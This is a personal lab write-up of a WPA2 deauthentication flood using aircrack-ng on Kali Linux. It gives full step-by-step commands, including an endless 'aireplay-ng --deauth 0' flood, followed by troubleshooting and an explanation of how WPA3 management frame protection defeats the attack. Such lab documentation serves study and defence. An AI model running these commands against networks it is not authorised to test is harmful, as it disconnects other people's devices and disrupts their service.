# WiFi DoS Attack — Lab Notes

Personal documentation of a WPA2 deauthentication attack tested on my own network for educational purposes. This repo covers how the attack works, the tools used, errors encountered, and key takeaways about WiFi security.

> **Disclaimer:** Everything documented here was performed on my own network with full ownership. Performing this attack on any network you do not own is illegal under India's IT Act and similar laws worldwide. This repo is strictly for education.

---

## Overview

| Detail | Info |
| --- | --- |
| Date | May 22, 2026 |
| OS | Kali Linux (running in VirtualBox) |
| Tools | aircrack-ng suite |
| Hardware | TP-Link WiFi Adapter (₹650) |
| Target | My own home network (WPA2) |
| Attack Type | Deauthentication Flood (DoS) |

---

## How the Attack Works

WPA2 uses management frames to handle connections between a router and its clients. One of these is the **deauthentication frame** — it tells a device to disconnect from the network.

The core flaw: **these frames have no authentication or signature**. Any device that knows the router's BSSID (which is publicly broadcast every 100ms in beacon frames) can forge a deauth packet and send it to any client. The client receives it, trusts it blindly, and disconnects.

Sending these in a continuous loop keeps all devices on the network disconnected for as long as the attack runs.

---

## Requirements

- A computer running Kali Linux (bare metal or VirtualBox)
- A WiFi adapter that supports monitor mode and packet injection
  - Used: TP-Link adapter (~₹650)
  - Check compatibility at [aircrack-ng compatible adapters list](https://www.aircrack-ng.org/doku.php?id=compatible_cards)
- aircrack-ng suite (pre-installed on Kali)

---

## If You're Running Kali in VirtualBox

By default, VirtualBox doesn't give your Kali VM access to the physical USB WiFi adapter. You have to pass it through manually. Here's how:

**Step 1** — Plug your WiFi adapter into your computer before starting the VM.

**Step 2** — In the VirtualBox menu bar (while the VM is running), go to **Devices > USB** and look for your adapter in the list. It'll show up as something like "Realtek 802.11n NIC" or similar. Click on it to connect it to the VM.

![VirtualBox USB passthrough showing Realtek 802.11n NIC selected under Devices > USB]

If you don't see it there, go to **Devices > USB > USB Settings** and add a USB filter for your adapter so VirtualBox always captures it on startup.

**Step 3** — Inside your Kali terminal, run `lsusb` to confirm the VM can see the adapter:

```bash
lsusb
```

You should see a line with your adapter's name (Realtek, Ralink, Atheros, etc.). If it shows up, you're good to continue.

> If VirtualBox USB passthrough isn't working at all, make sure you have the VirtualBox Extension Pack installed on your host machine. Without it, USB 2.0/3.0 passthrough doesn't work.

---

## How to Check If Your Adapter Supports Monitor Mode and Packet Injection

Not every WiFi adapter can do this. Most built-in laptop adapters can't. Before wasting time on the steps below, verify your adapter actually supports what we need.

**Check monitor mode support:**

```bash
sudo airmon-ng
```

This lists all wireless interfaces and their drivers. If your adapter shows up here with a chipset listed, it's a good sign. If it shows nothing, the adapter isn't being recognized at all.

**Test packet injection:**

First put the adapter in monitor mode (see Step 2 in the main steps), then run:

```bash
sudo aireplay-ng --test <INTERFACE>
```

If you see something like `Injection is working!` — you're all set. If it says injection failed or you get 0% success, your adapter doesn't support injection and won't work for this.

**Quick shortcut — just check the chipset:**

Run this to see what chipset your adapter uses:

```bash
lsusb -v 2>/dev/null | grep -i "idVendor\|idProduct\|iProduct"
```

Then search that chipset name on the [aircrack-ng compatible adapters list](https://www.aircrack-ng.org/doku.php?id=compatible_cards). Chipsets that are known to work well: **Atheros AR9271**, **Ralink RT3070**, **Realtek RTL8812AU**. The TP-Link adapter used here has RTL8812AU.

---

## How to Find Your Interface Name

A lot of beginners get stuck because they assume the interface is always `wlan0`, but that's not always true. Here's the right way to check.

Run this command:

```bash
ip link show
```

Or this one:

```bash
iwconfig
```

Look for an entry that says something like `wlan0`, `wlan1`, or `wlx...` (a long hex name). That long hex name like `wlx00c0ca96f9c1` is totally normal — it's just how some adapters identify themselves. Use whatever name shows up for you.

Once you put it in monitor mode (Step 2), some adapters rename it by adding `mon` at the end, like `wlan0mon`. Others keep the same name. Run `iwconfig` again after enabling monitor mode to see the current name — and use that name in all the commands going forward.

---

## Steps

> Before running any command, replace the placeholders with your actual values:
> - `<BSSID>` — your router's MAC address, looks like `4E:93:0B:2C:26:B1` (you'll get this from the scan in Step 3)
> - `<CHANNEL>` — the channel your network is on, like `4` or `11` (also from the scan)
> - `<INTERFACE>` — your adapter's name, like `wlan0` or `wlan1` (from `iwconfig`)

**Step 1 — Kill interfering processes**

NetworkManager and wpa_supplicant keep trying to manage your adapter in the background and will interfere. Kill them first:

```bash
sudo airmon-ng check kill
```

**Step 2 — Enable monitor mode**

This switches your adapter from normal mode (just connecting to networks) to monitor mode (listening to all traffic around it):

```bash
sudo airmon-ng start <INTERFACE>
```

After this, run `iwconfig` again to check if the interface name changed to something like `wlan0mon`. Use the new name in all further commands if it did.

**Step 3 — Scan nearby networks to find your target**

This shows all WiFi networks in range. You need to note down the **BSSID** (MAC address) and **CH** (channel) of your own network:

```bash
sudo airodump-ng <INTERFACE>
```

The output looks something like this:

```
BSSID              PWR  CH  ESSID
4E:93:0B:2C:26:B1  -42   4  MyHomeNetwork
```

Your BSSID is the MAC address column and CH is the channel. Copy them — you need both. Press `Ctrl+C` once you've noted them down.

**Step 4 — Lock onto your network (Terminal 1)**

Open a terminal and run this to focus on your specific network and channel. Keeping this running is important — it locks your adapter to the right channel so the attack works properly:

```bash
sudo airodump-ng -c <CHANNEL> --bssid <BSSID> <INTERFACE>

# Example:
# sudo airodump-ng -c 4 --bssid 4E:93:0B:2C:26:B1 wlan0mon
```

Leave this running and open a second terminal for the next step.

**Step 5 — Start the deauth flood (Terminal 2)**

`--deauth 0` means send forever. Press `Ctrl+C` when you want to stop:

```bash
sudo aireplay-ng --deauth 0 -a <BSSID> <INTERFACE>

# Example:
# sudo aireplay-ng --deauth 0 -a 4E:93:0B:2C:26:B1 wlan0mon
```

At this point any device connected to that network will keep getting kicked off as long as this runs.

**Step 6 — Stop and restore**

Press `Ctrl+C` in both terminals, then restore your adapter back to normal mode:

```bash
sudo airmon-ng stop <INTERFACE>
sudo systemctl restart NetworkManager
```

Your adapter will go back to normal and reconnect to your network automatically.

---

## Errors and Fixes

| Error | Cause | Fix |
| --- | --- | --- |
| `No such BSSID available` | Adapter jumping channels, not locked | Run Step 4 in Terminal 1 first before Step 5 |
| `AP uses channel 1, adapter on channel 4` | Wrong BSSID copied from scan output | Re-check and copy the correct BSSID |
| `wlan0mon: No such device` | Adapter does not create a virtual monitor interface | Use `wlan0` directly instead of `wlan0mon` |
| `0 packets captured` | Wrong driver loaded for the adapter | Reinstall the correct driver for your adapter model |
| Adapter not showing in VirtualBox USB menu | Extension Pack not installed or adapter plugged in after VM started | Install VirtualBox Extension Pack; plug adapter before booting VM |
| `lsusb` shows adapter but `iwconfig` doesn't | Driver not loaded | Run `sudo apt install realtek-rtl88xxau-dkms` for Realtek adapters |

---

## Why This Does Not Work on WPA3

WPA3 mandates **Management Frame Protection (802.11w)** — all management frames including deauth are cryptographically signed using session keys. A forged frame from an attacker carries an invalid or missing signature, and the client ignores it entirely.

This completely breaks the deauth attack workflow.

| Attack | WPA2 | WPA3 |
| --- | --- | --- |
| Deauth flood | Vulnerable | Blocked by MFP |
| Offline password cracking | Vulnerable | Blocked by SAE |
| Downgrade attack | Not applicable | Works if WPA2 fallback is enabled |

---

## Key Takeaways

- A ₹650 adapter is enough to bring down a WPA2 network
- The attack exploits a 20-year-old design gap in the 802.11 standard, not a bug
- WPA3 fixes this at the protocol level, but most home routers still run WPA2
- Strong, random passwords still matter even after patching the deauth issue
- Security is about raising the cost of an attack, not making it impossible

---

## References

- [Aircrack-ng Documentation](https://www.aircrack-ng.org/documentation.html)
- [Dragonblood — WPA3 Vulnerabilities (Mathy Vanhoef)](https://wpa3.mathyvanhoef.com/)
- [IEEE 802.11w — Management Frame Protection](https://en.wikipedia.org/wiki/IEEE_802.11w-2009)
- [Compatible WiFi Adapters for Packet Injection](https://www.aircrack-ng.org/doku.php?id=compatible_cards)
